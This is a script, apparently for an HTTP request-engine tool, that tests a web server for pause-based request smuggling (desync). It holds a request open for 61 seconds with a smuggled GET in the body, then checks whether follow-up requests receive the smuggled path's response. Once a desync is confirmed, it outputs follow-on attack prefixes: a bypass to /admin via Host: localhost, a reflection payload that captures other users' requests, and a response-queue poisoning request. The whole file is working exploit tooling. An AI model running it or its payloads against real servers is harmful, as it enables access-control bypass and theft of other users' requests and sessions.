// Pause-based desync (HTTP Request Smuggler): target.req (no %s, with a Content-Length header) is sent with a smuggled GET /favicon.ico as body (or base_input as a custom late request), held back 61 s or until the server answers, then target.req again on the same connection; three turns; confirmed only when 3 answered baselines agree, the follow-up carries the late path's control answer twice, and a no-prefix control stays clean; otherwise open with the reason. Prints one JSON verdict line with next and uses.
fn queue_requests(target, wordlists) {
    if !target.req.contains("Content-Length: ") { throw "smuggle-pause: target.req needs a Content-Length header"; }
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, requests_per_connection: 100, pipeline: false, max_retries_per_request: 0 });
    let canary = atk_word(12);
    let smuggled = if target.base_input == "" { default_smuggled(canary) } else { target.base_input };
    if !smuggled.contains("\r") { smuggled.replace("\n", "\r\n"); }
    let head = target.req.sub_string(0, target.req.index_of("\r\n\r\n") + 4);
    engine.set_state("prefix", smuggled);
    engine.set_state("base", ());
    engine.set_state("proof", ());
    engine.set_state("base_ok", 0);
    engine.set_state("base_agree", true);
    engine.set_state("usable", false);
    engine.set_state("sent", 0);
    engine.set_state("hits", 0);
    engine.set_state("odd", "");
    engine.set_state("noise", "");
    for i in 0..3 { engine.queue(target.req, (), #{ label: "baseline" }); }
    engine.queue(proof_request(smuggled), (), #{ label: "proof control" });
    for i in 0..2 { engine.queue(target.req, (), #{ label: "control" }); }
    for turn in 0..3 {
        engine.queue(head + smuggled, (), #{ label: "paused", pause_before: 0 - smuggled.len(), pause_time: 61000 });
        engine.queue(target.req, (), #{ label: "follow-up" });
    }
    engine.complete();
    let baselines = engine.state("base_ok");
    let agree = engine.state("base_agree");
    let odd = engine.state("odd");
    let noise = engine.state("noise");
    let proof = engine.state("proof");
    let base = engine.state("base");
    let hits = engine.state("hits");
    if baselines < 3 || !agree || proof == () {
        let why = if baselines < 3 { "fewer than 3 answered baselines" } else if !agree { "the baselines do not agree (changing page or rate limit)" } else { "the direct request for the late path did not answer cleanly" };
        finish(engine, "open", why + (if odd != "" { "; " + odd } else { "" }), hits, baselines);
        return;
    }
    if base != () && same_answer(proof, base) {
        finish(engine, "open", "the direct request for the late path did not answer distinctly from the baseline", hits, baselines);
        return;
    }
    if odd != "" {
        finish(engine, "open", odd, hits, baselines);
        return;
    }
    let verdict = if hits >= 2 {
        "confirmed"
    } else if noise != "" {
        "open"
    } else if hits == 1 {
        "open"
    } else {
        "not_shown"
    };
    let reason = if verdict == "confirmed" {
        "follow-up carried the late path's control answer " + hits + " times; baselines agree and the no-prefix control is clean"
    } else if noise != "" {
        noise
    } else if hits == 1 {
        "only one follow-up carried the late path proof; it did not repeat twice"
    } else {
        "no follow-up matched the late path's control answer"
    };
    finish(engine, verdict, reason, hits, baselines);
}
fn handle_response(req, interesting) {
    let engine = req.engine;
    engine.set_state("sent", engine.state("sent") + 1);
    let label = req.label;
    if label == "baseline" {
        if !is_answered(req) {
            if engine.state("odd") == "" { engine.set_state("odd", "baseline request failed or answered " + req.status + " (" + req.error + ")"); }
        } else if engine.state("base") == () {
            engine.set_state("base", req);
            engine.set_state("base_ok", 1);
        } else {
            engine.set_state("base_ok", engine.state("base_ok") + 1);
            if !same_answer(engine.state("base"), req) { engine.set_state("base_agree", false); }
        }
    } else if label == "proof control" {
        if !is_answered(req) {
            if engine.state("odd") == "" { engine.set_state("odd", "proof control request failed or answered " + req.status); }
        } else {
            engine.set_state("proof", req);
        }
    } else if label == "control" {
        if !is_answered(req) || engine.state("base") == () || !same_answer(engine.state("base"), req) {
            if engine.state("odd") == "" { engine.set_state("odd", "the control with the same shape but without the prefix did not stay clean"); }
        }
    } else if label == "paused" {
        if !is_answered(req) {
            if engine.state("noise") == "" { engine.set_state("noise", "paused request failed or answered " + req.status + " (" + req.error + ")"); }
            engine.set_state("usable", false);
        } else {
            engine.set_state("usable", !req.response.to_lower().contains("connection: close"));
        }
    } else if label == "follow-up" {
        if !is_answered(req) {
            if engine.state("noise") == "" { engine.set_state("noise", "follow-up request failed or answered " + req.status + " (" + req.error + ")"); }
        } else if engine.state("usable") && engine.state("proof") != () && same_answer(engine.state("proof"), req) && (engine.state("base") == () || !same_answer(engine.state("proof"), engine.state("base"))) {
            req.label = "victim";
            table.add(req);
            engine.set_state("hits", engine.state("hits") + 1);
        } else if engine.state("base") != () && !same_answer(engine.state("base"), req) {
            if engine.state("noise") == "" { engine.set_state("noise", "follow-up returned a response that was neither the baseline nor the late path's control"); }
        }
    }
}
fn is_answered(r) { r.status != 0 && r.error == () && r.status != 429 && r.status != 503 }
fn same_answer(a, b) {
    a.status == b.status
        && atk_mask(http_body(a.response)) == atk_mask(http_body(b.response))
        && atk_mask(atk_location(a.response)) == atk_mask(atk_location(b.response))
}
fn header_lines(req) {
    let out = [];
    let sep = req.index_of("\r\n\r\n");
    let head = if sep >= 0 { req.sub_string(0, sep) } else { req };
    let lines = head.split("\r\n");
    for i in 0..lines.len() {
        if i > 0 && lines[i].contains(":") { out.push(lines[i]); }
    }
    out
}
fn header_name(line) {
    let i = line.index_of(":");
    if i <= 0 { "" } else { line.sub_string(0, i).trim().to_lower() }
}
fn header_value(line) {
    let i = line.index_of(":");
    if i < 0 { "" } else { line.sub_string(i + 1).trim() }
}
fn proof_request(prefix) {
    let pline = prefix.split("\r\n")[0];
    let pparts = pline.split(" ");
    let tline = target.req.split("\r\n")[0];
    let tparts = tline.split(" ");
    let method = if pparts.len() > 0 && pparts[0] != "" { pparts[0] } else if tparts.len() > 0 { tparts[0] } else { "GET" };
    let path = if pparts.len() > 1 { pparts[1] } else if tparts.len() > 1 { tparts[1] } else { "/" };
    let merged = #{};
    for line in header_lines(target.req) {
        let n = header_name(line);
        if n != "" && n != "content-length" && n != "transfer-encoding" { merged[n] = line; }
    }
    for line in header_lines(prefix) {
        let n = header_name(line);
        if n != "" { merged[n] = line; }
    }
    let head = method + " " + path + " HTTP/1.1";
    for n in merged.keys() { head += "\r\n" + merged[n]; }
    let body = "";
    let psep = prefix.index_of("\r\n\r\n");
    if psep >= 0 { body = prefix.sub_string(psep + 4); }
    let has_cl = false;
    let cl = 0;
    for n in merged.keys() {
        if n == "content-length" { has_cl = true; cl = parse_int(header_value(merged[n])); }
    }
    if has_cl && cl > body.len() {
        for i in 0..(cl - body.len()) { body += "x"; }
    }
    head + "\r\n\r\n" + body
}
fn default_smuggled(canary) {
    "GET /favicon.ico?" + canary + "=1 HTTP/1.1\r\nX: Y"
}
fn host() {
    let h = if target.endpoint.contains("://") { target.endpoint.split("://")[1] } else { "localhost" };
    let cut = -1;
    for ch in ["/", "?", "#"] {
        let i = h.index_of(ch);
        if i >= 0 && (cut < 0 || i < cut) { cut = i; }
    }
    if cut >= 0 { h = h.sub_string(0, cut); }
    h
}
fn next_call(example, request, prefix) {
    let o = #{ example: example, request: request };
    if prefix != "" { o.base_input = prefix; }
    if target.endpoint != "" { o.endpoint = target.endpoint; }
    o
}
fn finish(engine, verdict, reason, hits, baselines) {
    let h = host();
    let next = next_call("smuggle-pause", target.req, "");
    let uses = [];
    if verdict == "confirmed" {
        uses.push(#{ name: "bypass", intruder: next_call("smuggle-pause", target.req, "GET /admin HTTP/1.1\r\nHost: localhost\r\nX: Y") });
        uses.push(#{ name: "reflect", intruder: next_call("smuggle-pause", target.req, "POST /reflect HTTP/1.1\r\nHost: " + h + "\r\nContent-Length: " + target.req.len() + "\r\n\r\n") });
        uses.push(#{ name: "queue", intruder: next_call("smuggle-pause", target.req, "GET /fjn404q" + randstr(8, true) + " HTTP/1.1\r\nHost: " + h + "\r\nX: Y") });
    }
    print(json_encode(#{
        verdict: verdict, class: "PAUSE", reason: reason, sent: engine.state("sent"), hits: hits,
        baselines: baselines, unsent: [],
        next: if verdict == "confirmed" { next } else { () },
        uses: uses
    }));
}
